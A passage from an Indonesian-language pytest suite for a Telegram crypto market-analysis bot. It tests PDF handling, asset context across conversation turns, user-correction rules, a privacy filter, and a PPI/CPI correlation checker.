        # Sapaan tidak boleh ikut menarik data lengkap satu aset, dan pertanyaan tentang
        # pasar SECARA KESELURUHAN bukan tentang aset giliran lalu.
        assert bot.aset_warisan("makasih", "9") == (None, None, None)
        assert bot.aset_warisan("kondisi pasar crypto gimana?", "9") == (None, None, None)
    finally:
        bot._muat_riwayat = asli



def test_tidak_ada_karakter_kendali_di_sumber():
    """Escape yang termakan di jalan menghasilkan bug DIAM.

    Penulisan lewat heredoc berkali-kali mengubah backslash-b jadi karakter backspace
    (0x08) di dalam string literal. Berkasnya tetap Python yang sah, ast.parse lolos, tes
    lain hijau — tapi regexnya berubah dari "batas kata" jadi "karakter backspace" dan
    TIDAK PERNAH cocok apa pun. Terjadi pada _PASAR_MENYELURUH: gerbangnya mati total dan
    hasil pengujiannya terlihat benar karena tertahan gerbang LAIN.

    Penjaga BOM dan ast.parse tidak menangkap ini — keduanya memeriksa hal yang berbeda.
    """
    import glob
    import io as _io
    kendali = {chr(8): "backspace (backslash-b termakan)",
               chr(27): "escape (backslash-e termakan)",
               chr(12): "formfeed (backslash-f termakan)",
               chr(7): "bell (backslash-a termakan)"}
    kena = []
    for pola in ("cloud/**/*.py", "tests/**/*.py"):
        for f in glob.glob(os.path.join(AKAR, pola), recursive=True):
            isi = _io.open(f, encoding="utf-8").read()
            for c, nama in kendali.items():
                if c in isi:
                    kena.append(os.path.relpath(f, AKAR) + ": " + nama)
    assert not kena, "karakter kendali di sumber: " + str(kena)


def test_balasan_mengalahkan_bawaan_giliran_terakhir():
    """Dua fitur baru bertabrakan: user membalas pesan SOL dari tiga minggu lalu sementara
    giliran terakhir membahas BTC. Konteks percakapan membuka benang SOL, tapi datanya
    dikumpulkan untuk BTC dan judulnya ikut mengklaim BTC — yang ditunjuk user justru
    satu-satunya yang tidak dipakai."""
    import time as _t
    hari, now = 86400, _t.time()
    riwayat = [
        dict(chat=bot._id_chat("9"), waktu=now - 20 * hari, waktu_utc="x",
             pesan="analisa SOL gimana?",
             balasan="BIAS SPOT: AKUMULASI. SOL di $214, invalidasi $198.",
             angka_kunci=["sol=214"]),
        dict(chat=bot._id_chat("9"), waktu=now - 1800, waktu_utc="x",
             pesan="btc naik sampai berapa?", balasan="BTC $81.150.",
             angka_kunci=["btc=81150"]),
    ]
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: riwayat
    bot._COCOK_CACHE.clear()
    balas = {"teks": "BIAS SPOT: AKUMULASI. SOL di $214, invalidasi $198.", "dari_bot": True}
    try:
        assert bot._simbol_terakhir("9") == "BTC", "prasyarat: giliran terakhir BTC"
        assert bot._simbol_dari_balasan("9", balas) == "SOL", "yang DIBALAS harus menang"
        assert bot._simbol_dari_balasan("9", None) is None
        assert bot.aset_warisan("menurutmu masih bisa naik?", "9", balas) == (
            "crypto", "SOL", "balas"), "yang dibalas diperiksa SEBELUM giliran terakhir"
        assert bot.aset_warisan("menurutmu masih bisa naik?", "9")[1] == "BTC"
        j = bot.judul_aset("SOL", "menurutmu masih valid?", "9", asal="balas")
        assert "SOL" in j and "membalas" in j.lower()
    finally:
        bot._muat_riwayat = asli
        bot._COCOK_CACHE.clear()


@pytest.mark.parametrize("teks,bawa", [
    ("menurutmu masih bisa naik?", True),
    # Pertanyaan tentang pasar SECARA KESELURUHAN bukan tentang aset giliran lalu.
    # Menariknya jadi analisa BTC bukan cuma salah data — judulnya ikut mengklaim
    # sesuatu yang tidak diminta user.
    ("gimana kondisi pasar crypto keseluruhan?", False),
    ("sentimen market gimana hari ini?", False),
    ("altcoin season sudah mulai belum?", False),
    ("dominance gimana sekarang?", False),
    ("makasih ya", False),
    ("halo", False),
])
def test_bawa_aset_tidak_menyambar_pertanyaan_pasar_menyeluruh(teks, bawa):
    picu = bool(not bot._PASAR_MENYELURUH.search(teks)
                and (bot.pesan_pasar(teks) or bot._MINTA_PANTAU.search(teks.lower())))
    assert picu is bawa, teks


def test_judul_aset_tanpa_markdown():
    """Telegram dikirim TANPA parse_mode, jadi bintang tampil mentah di layar. Aturan itu
    sudah tertulis di analisa.md untuk model, dan berlaku sama untuk teks tempelan kode."""
    import time as _t
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [dict(chat=bot._id_chat("9"), waktu=_t.time() - 1800,
                                      waktu_utc="x", pesan="btc naik sampai berapa?",
                                      balasan="BTC $81.150.", angka_kunci=[])]
    try:
        for simbol, teks, asal in [("SHORT", "koreksi untuk short term", None),
                                   ("BTC", "bagaimana pandanganmu?", "lanjut"),
                                   ("SOL", "menurutmu masih valid?", "balas")]:
            j = bot.judul_aset(simbol, teks, "9", asal=asal)
            assert j and "*" not in j and "_" not in j and "`" not in j, (simbol, j)
    finally:
        bot._muat_riwayat = asli
    # Ketiga cabang judul_aset sudah diuji di atas lewat hasilnya yang sebenarnya.
    # Memindai sumbernya justru salah tuduh: docstring-nya memuat "**BTC**" sebagai
    # CONTOH yang dilarang, dan itu memang harus ada di sana.


def _upd_dok(dok=None, **msg):
    m = dict(msg, chat={"id": 9})
    if dok is not None:
        m["document"] = dok
    return [{"update_id": 1, "message": m}]


@pytest.mark.parametrize("nama,dok,teks,diterima,is_pdf", [
    ("PDF + caption", {"file_id": "F1", "file_name": "wp.pdf",
                       "mime_type": "application/pdf"}, "ini aman?", True, True),
    # PDF TANPA caption dulu dibuang di parser: pesannya tidak punya teks maupun foto,
    # jadi user mengirim berkas lalu tidak menerima balasan apa pun dan tidak ada
    # jejaknya di log.
    ("PDF tanpa caption", {"file_id": "F2", "file_name": "wp.pdf",
                           "mime_type": "application/pdf"}, "", True, True),
    # Sebagian klien mengirim mime generik; namanya yang menentukan.
    ("PDF lewat nama saja", {"file_id": "F3", "file_name": "laporan.PDF",
                             "mime_type": "application/octet-stream"}, "", True, True),
    # Jenis lain tetap SAMPAI ke process supaya user diberi tahu, bukan didiamkan.
    ("dokumen bukan PDF", {"file_id": "F4", "file_name": "data.xlsx",
                           "mime_type": "application/vnd.ms-excel"}, "", True, False),
])
def test_pdf_terbaca_dari_update_telegram(nama, dok, teks, diterima, is_pdf):
    hasil = bot.actionable_messages(_upd_dok(dok, caption=teks), {"9"})
    assert bool(hasil) is diterima, nama
    assert len(hasil[0]) == 6, "arity berubah -> bot_daemon harus ikut"
    assert hasil[0][5]["pdf"] is is_pdf, nama


def test_pesan_biasa_tidak_terpengaruh_dukungan_pdf():
    assert bot.actionable_messages(_upd_dok(None, text="halo"), {"9"})[0][5] is None
    assert not bot.actionable_messages(_upd_dok(None), {"9"}), "pesan kosong tetap dibuang"


def _pdf_palsu(tmpdir, halaman, baris_per_hal):
    reportlab = pytest.importorskip("reportlab")   # noqa: F841
    from reportlab.pdfgen import canvas
    p = os.path.join(tmpdir, f"uji_{halaman}_{baris_per_hal}.pdf")
    c = canvas.Canvas(p)
    for h in range(halaman):
        for i in range(baris_per_hal):
            c.drawString(72, 800 - i * 14, f"Baris {i} halaman {h}: tokenomics dan unlock.")
        c.showPage()
    c.save()
    return p


@pytest.mark.parametrize("halaman,baris,ditandai_pindai", [
    (1, 1, False),      # memo satu paragraf: pendek TAPI sah
    (3, 20, False),     # whitepaper biasa
    (8, 0, True),       # hasil pindai: nol teks di semua halaman
])
def test_ambang_pindai_diukur_per_halaman(tmp_path, halaman, baris, ditandai_pindai):
    """Ambang mutlak menuduh dokumen satu halaman yang memang pendek sebagai hasil
    pindai, dan tuduhan itu mengubah cara model memperlakukan isinya. Halaman pindai
    menghasilkan NOL teks, bukan sedikit."""
    pytest.importorskip("pypdf")
    h = bot.baca_pdf(_pdf_palsu(str(tmp_path), halaman, baris))
    assert h["halaman"] == halaman
    assert bool(h["catatan"]) is ditandai_pindai, h


def test_pdf_rusak_dan_pypdf_absen_tidak_meledak():
    """Ekstraksi yang gagal harus jadi CATATAN, bukan exception: kegagalan yang lolos
    ke atas membuat user menerima galat internal alih-alih alasan yang bisa dimengerti."""
    import tempfile as _tf
    p = os.path.join(_tf.mkdtemp(), "rusak.pdf")
    with open(p, "wb") as f:
        f.write(b"bukan pdf sama sekali")
    if __import__("importlib").util.find_spec("pypdf"):
        h = bot.baca_pdf(p)
        assert h["teks"] == "" and h["catatan"], h
    asli = bot._pypdf
    bot._pypdf = lambda: None
    try:
        h = bot.baca_pdf(p)
        assert h["teks"] == "" and "pypdf" in h["catatan"]
    finally:
        bot._pypdf = asli


def test_pypdf_tidak_dipasang_dari_dalam_tes():
    """Suite ini hermetik terhadap jaringan lewat blokir socket, tapi pip jalan di
    SUBPROCESS sehingga blokir itu tidak berlaku — yang terjadi bukan gagal cepat
    melainkan menggantung sampai timeout 180 detik."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def _pypdf(")
    blok = src[i:src.index("def baca_pdf(")]
    assert "PYTEST_CURRENT_TEST" in blok, "pemasangan harus dilewati di dalam tes"
    # Dibandingkan dengan PEMANGGILAN pip-nya, bukan kata "pip" — kata itu muncul lebih
    # dulu di komentar yang menjelaskan justru kenapa penjaga ini ada.
    assert blok.index("PYTEST_CURRENT_TEST") < blok.index('"install"'), "dicek SEBELUM pip"


def test_prompt_pdf_menyebut_batas_yang_sebenarnya():
    """Yang dilaporkan ke model harus angka apa adanya: halaman, karakter, dan apakah
    dokumennya terpotong. Tanpa itu ia menyimpulkan seolah sudah membaca semuanya."""
    hasil = {"teks": "Total supply 1.000.000.000", "halaman": 12, "terpotong": True,
             "catatan": None}
    p = bot.build_pdf_prompt("ini aman?", hasil, "wp.pdf", "/tmp/a.pdf")
    assert "Halaman: 12" in p and "DIPOTONG" in p and "ini aman?" in p
    assert "Total supply 1.000.000.000" in p
    # Lapisan teks kosong -> satu-satunya jalan model MELIHAT halamannya sendiri.
    kosong = {"teks": "", "halaman": 8, "terpotong": False, "catatan": "hasil pindai"}
    p2 = bot.build_pdf_prompt("", kosong, "pindai.pdf", "/tmp/b.pdf")
    assert "tool Read" in p2 and "/tmp/b.pdf" in p2 and "hasil pindai" in p2


def test_prompt_pdf_melarang_markdown():
    """Telegram dikirim tanpa parse_mode; bintang tampil mentah di layar."""
    t = open(os.path.join(AKAR, "cloud", "prompts", "pdf.md"), encoding="utf-8").read()
    assert "Tanpa markdown" in t


def test_bobot_pdf_tidak_selalu_tier_termahal():
    """Putaran adalah PENGALI, bukan sekadar batas: isi dokumen sudah ditempel di prompt,
    tapi tiap putaran tool mengirim ULANG seluruh prompt. 45 putaran pada whitepaper 22 rb
    karakter berarti membayar dokumen yang sama sampai 45 kali."""
    kecil = {"teks": "x" * 5000, "halaman": 3, "terpotong": False, "catatan": None}
    sedang = {"teks": "x" * 22000, "halaman": 9, "terpotong": False, "catatan": None}
    besar = {"teks": "x" * 50000, "halaman": 80, "terpotong": True, "catatan": None}
    pindai = {"teks": "", "halaman": 8, "terpotong": False, "catatan": "pindai"}

    m, put, tk = bobot_pdf_(kecil, "ini dokumen apa?")
    assert m == bot.MODEL_NARASI and put <= 8, (m, put, tk)
    m, put, tk = bobot_pdf_(sedang, "ringkas dong")
    assert m == bot.MODEL_NARASI and put <= 12, (m, put, tk)
    # Penilaian & dokumen besar tetap dapat model terkuat.
    for h, q in ((sedang, "apa risikonya?"), (besar, "ringkas dong")):
        m, put, tk = bobot_pdf_(h, q)
        assert m == bot.MODEL_SYNTH, (q, m, tk)
    # Tanpa lapisan teks model harus merender halamannya sendiri -> butuh putaran lebih.
    m, put, tk = bobot_pdf_(pindai, "ini apa?")
    assert m == bot.MODEL_SYNTH and put >= 14 and "PINDAI" in tk
    # Semuanya harus JAUH di bawah 45 putaran yang dipakai sebelumnya.
    for h in (kecil, sedang, besar, pindai):
        for q in ("ringkas dong", "apa risikonya?"):
            assert bobot_pdf_(h, q)[1] <= 16


def bobot_pdf_(h, q):
    return bot.bobot_pdf(h, q)


@pytest.mark.parametrize("q", ["apa risikonya?", "tokenomicsnya gimana?",
                               "prospeknya bagaimana?", "ini aman?"])
def test_akhiran_indonesia_tidak_menurunkan_kelas(q):
    """Akhiran Indonesia menempel langsung: "risikonya", "tokenomicsnya". Dengan batas
    kata telanjang, justru bentuk yang PALING lazim diucapkan tidak pernah cocok — dan
    pertanyaan penilaian diam-diam turun kelas jadi sekadar membaca. Terlihat saat
    diukur, bukan saat kodenya dibaca ulang."""
    h = {"teks": "x" * 22000, "halaman": 9, "terpotong": False, "catatan": None}
    assert bot.bobot_pdf(h, q)[0] == bot.MODEL_SYNTH, q


def test_pangkas_memilih_halaman_relevan_bukan_memotong_depan():
    """Memotong dari depan pada laporan 60 halaman membuang justru bagian yang ditanya —
    dan yang tersisa terlihat lengkap, sehingga jawabannya percaya diri untuk bagian yang
    salah."""
    hal = []
    for i in range(1, 61):
        isi = f"Bagian rutin nomor {i}. " * 40
        if i == 47:
            isi = "JADWAL UNLOCK: tim 20 persen cliff 12 bulan, vesting 36 bulan. " * 12
        hal.append("--- halaman " + str(i) + " ---" + chr(10) + isi)
    teks = (chr(10) * 2).join(hal)
    assert len(teks) > bot.PDF_BUDGET_PROMPT, "prasyarat: memang melebihi pagu"
    dipakai, dibuang = bot.pangkas_relevan(teks, "bagaimana jadwal unlock timnya?",
                                           bot.PDF_BUDGET_PROMPT)
    assert len(dipakai) <= bot.PDF_BUDGET_PROMPT and dibuang > 0
    assert "halaman 47" in dipakai, "halaman yang ditanya harus ikut"
    assert "--- halaman 1 ---" in dipakai, "halaman pertama (judul) selalu ikut"
    assert "halaman 47" not in teks[:bot.PDF_BUDGET_PROMPT], "prasyarat: potong depan gagal"
    # Muat seluruhnya kalau memang cukup.
    utuh, nol = bot.pangkas_relevan("pendek saja", "apa pun", bot.PDF_BUDGET_PROMPT)
    assert utuh == "pendek saja" and nol == 0


def test_seed_dokumen_dimuat_dan_bertingkat():
    """Seed baru harus BENAR-BENAR sampai ke prompt — seed yang ditulis tapi tidak pernah
    dimuat adalah biaya menulis tanpa efek apa pun. `inti` (3 rb token) hanya untuk
    pertanyaan penilaian; untuk sekadar membaca ia cuma ongkos."""
    assert os.path.exists(os.path.join(AKAR, "cloud", "prompts", "peran", "dokumen.md"))
    h = {"teks": "Tokenomics ACME. " * 300, "halaman": 9, "terpotong": False,
         "catatan": None}
    ringan = bot.build_pdf_prompt("ini dokumen apa?", h, "wp.pdf", "/tmp/x.pdf",
                                  dalam=False)
    berat = bot.build_pdf_prompt("apa risikonya?", h, "wp.pdf", "/tmp/x.pdf", dalam=True)
    assert "PEMBACA DOKUMEN" in ringan and "PEMBACA DOKUMEN" in berat
    assert len(berat) > len(ringan), "tingkat DALAM memuat inti juga"
    # Dan pdf.md tidak boleh mengulang isi seed — itu membayar dua kali.
    mode = open(os.path.join(AKAR, "cloud", "prompts", "pdf.md"), encoding="utf-8").read()
    assert "Tanpa markdown" in mode
    assert len(mode) < 2000, "prompt mode harus ramping; disiplinnya ada di seed"


@pytest.fixture
def masukan_tmp(tmp_path):
    """Arahkan simpanan masukan ke tmp. Tanpa ini tes menulisi cloud/data/ produksi."""
    sys.path.insert(0, os.path.join(AKAR, "cloud"))
    import masukan
    asli_path, asli_modul = masukan.MASUKAN_PATH, bot._masukan
    masukan.MASUKAN_PATH = str(tmp_path / "masukan.jsonl")
    bot._masukan = lambda: masukan
    try:
        yield masukan
    finally:
        masukan.MASUKAN_PATH = asli_path
        bot._masukan = asli_modul


@pytest.mark.parametrize("teks,masukan_bukan_pertanyaan", [
    ("jangan pakai 4H lagi ya, harusnya H4", True),
    ("mulai sekarang jawabannya lebih ringkas", True),
    ("koreksi: RSI itu bukan indikator tren", True),
    ("pelajari ini", True),
    ("kedepannya sebutkan sumbernya", True),
    # Pertanyaan pasar biasa TIDAK boleh dibaca sebagai koreksi cara kerja: aturan
    # sampah ikut ke SETIAP prompt sesudahnya, jadi salah tangkap di sini mahal.
    ("btc gimana hari ini?", False),
    ("analisa SOL dong", False),
    ("jangan lupa cek funding", False),
    ("berapa target realistisnya?", False),
])
def test_deteksi_masukan_bukan_pertanyaan_biasa(teks, masukan_bukan_pertanyaan):
    assert bot.minta_belajar(teks) is masukan_bukan_pertanyaan, teks


def test_aturan_ditegakkan_kode_bukan_diharapkan(masukan_tmp):
    """Menyimpan koreksi user lalu berharap model mengingatnya adalah kegagalan senyap
    yang proyek ini hindari di tempat lain. Aturan berbentuk "jangan X, pakai Y" adalah
    penggantian literal — dikerjakan kode, tanpa memanggil model."""
    e, err = masukan_tmp.tambah("Timeframe jam ditulis H4, bukan 4H",
                                jangan="4H", pakai="H4", sumber="teks")
    assert e and e["jangan"] == "4H"
    body = ("BIAS SPOT: AKUMULASI" + chr(10) + "Harga $214,50" + chr(10)
            + "Invalidasi $198" + chr(10) + "Target: $232" + chr(10) + chr(10)
            + "Di 4H strukturnya masih naik.")
    langgar = bot.audit_masukan(body)
    assert len(langgar) == 1, langgar
    baru, sisa = bot.perbaiki_masukan(body, langgar)
    assert "H4 strukturnya" in baru and "4H" not in baru and sisa == []
    # Baris panggilan yang dinilai rapor.py harus selamat.
    sys.path.insert(0, os.path.join(AKAR, "cloud"))
    import rapor
    assert rapor.urai_panggilan(baru), "penggantian tidak boleh merusak jejak rekam"


def test_aturan_tanpa_pengganti_dilaporkan_bukan_didiamkan(masukan_tmp):
    """Aturan yang tidak punya penggantinya tidak bisa dibetulkan sendiri. Membiarkannya
    lewat membuat user mengira masukannya sudah dipatuhi."""
    masukan_tmp.tambah("Jangan menggurui", jangan="perlu diingat bahwa", sumber="teks")
    body = "Perlu diingat bahwa pasar bisa berbalik."
    langgar = bot.audit_masukan(body)
    baru, sisa = bot.perbaiki_masukan(body, langgar)
    assert len(langgar) == 1 and baru == body and len(sisa) == 1
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("langgar = audit_masukan(body)")
    assert "Masukanmu belum sepenuhnya kuikuti" in src[i:i + 2500],         "sisa pelanggaran harus sampai ke user"


def test_masukan_masuk_ke_setiap_prompt(masukan_tmp):
    """Disuntikkan lewat header_waktu(), yang dilewati SEMUA mode — teks, gambar, PDF,
    analisa, narasi. Kalau tiap perakit prompt harus mengingatnya sendiri, yang
    ditambahkan nanti pasti ada yang lupa."""
    masukan_tmp.tambah("Timeframe jam ditulis H4, bukan 4H", jangan="4H", pakai="H4")
    h = bot.header_waktu()
    assert "MASUKAN USER YANG SUDAH BERLAKU" in h and "H4" in h
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def header_waktu(")
    assert "blok_masukan()" in src[i:src.index("def build_analisa_prompt")]


def test_masukan_menolak_data_pribadi(masukan_tmp):
    """Repo ini PUBLIK dan riwayat git permanen. Penyaringnya sama dengan memori.py
    supaya cuma ada SATU definisi 'data pribadi' — dua definisi berarti salah satunya
    pasti tertinggal saat diperbarui."""
    e, err = masukan_tmp.tambah(
        "Ingat dompet saya 0x742d35Cc6634C0532925a3b844Bc454e4438f44e")
    assert e is None and "privasi" in (err or "").lower()
    assert not os.path.exists(masukan_tmp.MASUKAN_PATH) or         "0x742d35" not in open(masukan_tmp.MASUKAN_PATH, encoding="utf-8").read()


def test_masukan_tidak_menumpuk_duplikat_dan_bisa_dicabut(masukan_tmp):
    """User sering mengulang koreksi yang sama; duplikatnya memakan jatah MAKS_AKTIF
    tanpa menambah apa pun, dan jatah itu yang membatasi biaya token tiap pesan."""
    a, _ = masukan_tmp.tambah("Jawaban lebih ringkas")
    b_, catatan = masukan_tmp.tambah("jawaban   LEBIH ringkas")
    assert b_["id"] == a["id"] and "sudah ada" in catatan
    assert len(masukan_tmp.aktif()) == 1
    assert masukan_tmp.nonaktifkan(a["id"]) and masukan_tmp.aktif() == []
    # Barisnya tidak dihapus — jejaknya harus tetap ada.
    assert len(masukan_tmp.baca_semua()) == 1


def test_masukan_dibatasi_supaya_tidak_membengkak(masukan_tmp):
    """Masukan yang menumpuk berbulan-bulan pelan-pelan memakan jendela konteks SETIAP
    pesan — biaya yang tidak pernah terlihat karena bertambahnya sedikit demi sedikit."""
    for i in range(masukan_tmp.MAKS_AKTIF + 8):
        masukan_tmp.tambah(f"Aturan nomor {i}")
    assert len(masukan_tmp.aktif()) == masukan_tmp.MAKS_AKTIF
    assert len(masukan_tmp.blok_prompt()) < 4000
    panjang = masukan_tmp.tambah("x" * 400)[0]["aturan"]
    assert len(panjang) <= masukan_tmp.ATURAN_MAKS + 1


def test_masukan_ikut_tercommit():
    """Aturan yang dipelajari hilang setiap run selesai kalau tidak ikut di-commit —
    dan fitur ini seluruhnya bergantung pada aturannya bertahan antar-run."""
    assert "cloud/data/masukan.jsonl" in _berkas_disimpan_workflow()


@pytest.mark.parametrize("sumber", ["teks", "gambar", "pdf"])
def test_belajar_dari_ketiga_jalur_masuk(sumber):
    """Masukan bisa datang sebagai teks, gambar, atau PDF. Ketiga cabang harus
    memanggil pembelajarannya — cabang yang lupa berarti masukan lewat jalur itu
    hilang tanpa jejak."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert 'belajar_dari(token, chat_id, text, body, sumber="' + sumber + '")' in src


def test_sys_path_tidak_tumbuh_di_jalur_panas():
    """Menyisipkan sys.path berulang adalah kebocoran yang tidak pernah memunculkan error.

    Delapan fungsi menyisipkan jalur tiap dipanggil, dan sebagian ada di jalur panas:
    header_waktu() untuk SETIAP prompt, audit_* untuk setiap balasan. bot_oneshot.py
    terbatas satu run, tapi bot_daemon.py jalan terus-menerus — 200 pesan menumbuhkan
    sys.path dari 11 jadi 612 entri, dan Python memindainya SECARA LINIER tiap impor.
    Terukur: 300 resolusi impor makan 241 ms pada 11 entri, 60.481 ms pada 1.211 entri.
    """
    awal = len(sys.path)
    for _ in range(200):
        bot.header_waktu()
        bot.audit_masukan("teks balasan biasa")
        bot.audit_imbalan("teks balasan biasa")
    tumbuh = len(sys.path) - awal
    assert tumbuh <= 3, f"sys.path tumbuh {tumbuh} entri untuk 200 pesan"
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    # Satu-satunya sys.path.insert yang boleh tersisa ada DI DALAM penjaganya sendiri.
    assert src.count("sys.path.insert(0, ") == 1, "pakai _pastikan_path(), bukan insert langsung"
    i = src.index("def _pastikan_path(")
    assert "sys.path.insert(0, " in src[i:i + 1200]


def test_pengganti_aturan_diperlakukan_literal(masukan_tmp):
    r"""re.sub menafsirkan "\1" dan "\g<0>" di dalam PENGGANTI sebagai rujukan grup.

    Diuji sebelum diperbaiki: pakai="\g<0>x" menghasilkan "RSIx" (bukan teks aslinya),
    dan pakai="\1 indeks" melempar re.error sehingga aturannya diam-diam tidak pernah
    berlaku. Nilai itu datang dari ekstraksi model atas kalimat user, jadi isinya tidak
    bisa dipercaya bebas karakter khusus.
    """
    body = "SOL naik, RSI 58."
    for pakai in (r"\g<0>x", r"\1 indeks", "indeks kekuatan", "$100 & <tanda>"):
        masukan_tmp.MASUKAN_PATH = str(tmp_path_baru())
        masukan_tmp.tambah("uji", jangan="RSI", pakai=pakai)
        baru, sisa = bot.perbaiki_masukan(body, bot.audit_masukan(body))
        assert pakai in baru, (pakai, baru)
        assert sisa == [], pakai


def tmp_path_baru():
    import tempfile
    import pathlib
    return pathlib.Path(tempfile.mkdtemp()) / "m.jsonl"


def _pc():
    sys.path.insert(0, os.path.join(AKAR, "cloud")) if os.path.join(AKAR, "cloud") not in sys.path else None
    import ppi_cpi
    return ppi_cpi


def test_ppi_cpi_geser_bulan_dan_mom():
    """Aritmetika bulan yang salah menggeser SELURUH studi satu bulan tanpa satu error
    pun — hasilnya tetap terlihat masuk akal, cuma mengukur hubungan yang lain."""
    pc = _pc()
    assert pc.geser_bulan("2026-1", -1) == "2025-12"
    assert pc.geser_bulan("2025-12", 1) == "2026-1"
    assert pc.geser_bulan("2026-3", -5) == "2025-10"
    seri = {"2026-1": 100.0, "2026-2": 101.0}
    assert round(pc.mom(seri, "2026-2"), 4) == 1.0
    assert pc.mom(seri, "2026-1") is None      # bulan sebelumnya tidak ada
    assert pc.mom({"2026-1": 0.0, "2026-2": 5.0}, "2026-2") is None   # pembagi nol


def test_ppi_cpi_korelasi_dan_arah():
    pc = _pc()
    n = pc.MINIMUM_SAMPEL + 6
    naik = list(range(n))
    assert round(pc.korelasi(naik, naik), 3) == 1.0
    assert round(pc.korelasi(naik, [-v for v in naik]), 3) == -1.0
    assert pc.korelasi([1, 2], [1, 2]) is None, "sampel kecil harus menolak, bukan menebak"
    assert pc._arah_cocok([1, -1, 1], [1, -1, -1]) == pytest.approx(66.67, abs=0.1)


def test_ppi_cpi_menolak_prediktor_palsu():
    """Kontrol negatif. Alat ini dibuat supaya bot berhenti menebak — kalau angka acak
    pun lolos jadi 'sinyal', alatnya justru memperparah masalah yang mau diobati."""
    import random
    pc = _pc()
    rng = random.Random(7)
    y = [rng.gauss(0, 0.1) for _ in range(120)]
    for i in range(3):
        palsu = [rng.gauss(0, 0.3) for _ in y]
        h = {"korelasi": pc.korelasi(palsu, y), "arah_cocok_persen": pc._arah_cocok(palsu, y),
             "luar_sampel": pc.uji_luar_sampel(palsu, y),
             "acak": pc.uji_acak(palsu, y, putaran=300, benih=i), "per_rezim": {}}
        assert "TIDAK ADA EDGE" in pc.vonis(h) or "TIDAK MEYAKINKAN" in pc.vonis(h), h


def test_ppi_cpi_vonis_menyebut_rezim_yang_mati():
    """Versi pertama pemeriksa ini meloloskan hubungan yang di era 2013-2019 korelasinya
    0,022 — praktis nol — sebagai "konsisten", cuma karena angkanya kebetulan positif.
    Padahal justru itu peringatan terpentingnya: hidup di rezim inflasi tinggi, mati di
    rezim tenang, dan rata-rata seluruh periode menyembunyikannya."""
    pc = _pc()
    h = {"korelasi": 0.30, "arah_cocok_persen": 57.0,
         "luar_sampel": {"korelasi_uji": 0.34}, "acak": {"p_acak": 0.0},
         "per_rezim": {"2013-2019 (inflasi rendah)": {"korelasi": 0.022},
                       "2020-2022 (pandemi & lonjakan)": {"korelasi": 0.35}}}
    v = pc.vonis(h)
    assert "BERGANTUNG REZIM" in v and "2013-2019" in v, v
    # Kalau semua rezim hidup, vonisnya boleh lebih lunak.
    h["per_rezim"]["2013-2019 (inflasi rendah)"]["korelasi"] = 0.28
    assert "LEMAH TAPI NYATA" in pc.vonis(h)


def test_ppi_cpi_membedakan_lag_yang_sah_dari_yang_bersyarat():
    """Lag 'bulan sama' korelasinya lebih tinggi dan itu menggoda. Ia hanya sah kalau PPI
    benar-benar terbit LEBIH DULU dari CPI pada siklus itu — kalau tidak, itu hubungan
    sezaman, bukan ramalan. Syarat itu WAJIB ikut, tidak boleh dikutip telanjang."""
    src = open(os.path.join(AKAR, "cloud", "ppi_cpi.py"), encoding="utf-8").read()
    assert "SEBELUMNYA (selalu sah untuk meramal)" in src
    assert "SAMA (sah HANYA bila PPI terbit lebih dulu)" in src
    # Batas konseptualnya juga harus sampai ke model, bukan cuma ada di komentar kode.
    i = src.index('"wajib_dibaca"')
    blok = src[i:i + 1200]
    assert "sewa/OER" in blok and "Cleveland Fed" in blok


def test_ppi_cpi_terjangkau_dari_bot():
    """Skrip yang tidak pernah dipanggil sama saja tidak ada.

    Versi pertama tes ini cuma memeriksa nama berkasnya ADA di sumber dan regex-nya
    cocok — dan lulus, sementara blok PPI bersarang di data_proyeksi() yang hanya jalan
    kalau ada aset terdeteksi. "ppi hari ini gimana dampaknya ke cpi besok?" — pertanyaan
    PERSIS yang memicu dibuatnya sistem ini — tidak pernah menjalankannya. Maka tes ini
    menjalankan jalur process() SUNGGUHAN dan memeriksa datanya sampai ke prompt.
    """
    import tempfile as _tf
    asli = (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_ppi_cpi,
            bot.run_claude, bot.data_mentah_pasar, bot.data_mentah_crypto, bot.data_rilis)
    bot.data_rilis = lambda *a: "### PETA RILIS"
    bot.JEJAK_PATH = os.path.join(_tf.mkdtemp(), "d.json")
    bot.simpan_riwayat = lambda *a: None
    bot.send_message = lambda *a: True
    bot.data_mentah_pasar = lambda *a, **k: "### DATA"
    bot.data_mentah_crypto = lambda *a, **k: "### DATA"
    dipanggil, prompt = [], {}
    bot.data_ppi_cpi = lambda: (dipanggil.append(1), "### APAKAH PPI MEMPREDIKSI KEJUTAN CPI")[1]
    bot.run_claude = lambda p, *a, **k: (prompt.__setitem__("p", p), ("ok", None))[1]
    try:
        for teks, harus in [("ppi hari ini gimana dampaknya ke cpi besok?", True),
                            ("PPI naik, apa artinya buat CPI?", True),
                            ("emas setelah rilis ppi hari ini gimana?", True),
                            ("cpi besok bagaimana?", False)]:
            dipanggil.clear(); prompt.clear()
            bot.process("tok", "9", teks)
            sampai = "APAKAH PPI MEMPREDIKSI" in prompt.get("p", "")
            assert bool(dipanggil) is harus and sampai is harus, (teks, dipanggil, sampai)
    finally:
        (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_ppi_cpi,
         bot.run_claude, bot.data_mentah_pasar, bot.data_mentah_crypto,
         bot.data_rilis) = asli


def test_peta_rilis_terjangkau_dari_bot():
    """Run 38245922407: "apa yang terjadi pada harga btc pada saat cpi bulan september
    2026" dijawab "belum rilis, tanya ulang" — kejutan.py hanya jalan untuk pertanyaan
    PROYEKSI. Jalur process() sungguhan, sampai ke prompt."""
    import tempfile as _tf
    asli = (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_rilis,
            bot.run_claude, bot.data_mentah_pasar, bot.data_mentah_crypto)
    bot.JEJAK_PATH = os.path.join(_tf.mkdtemp(), "d.json")
    bot.simpan_riwayat = lambda *a: None
    bot.send_message = lambda *a: True
    bot.data_mentah_pasar = lambda *a, **k: "### DATA"
    bot.data_mentah_crypto = lambda *a, **k: "### DATA"
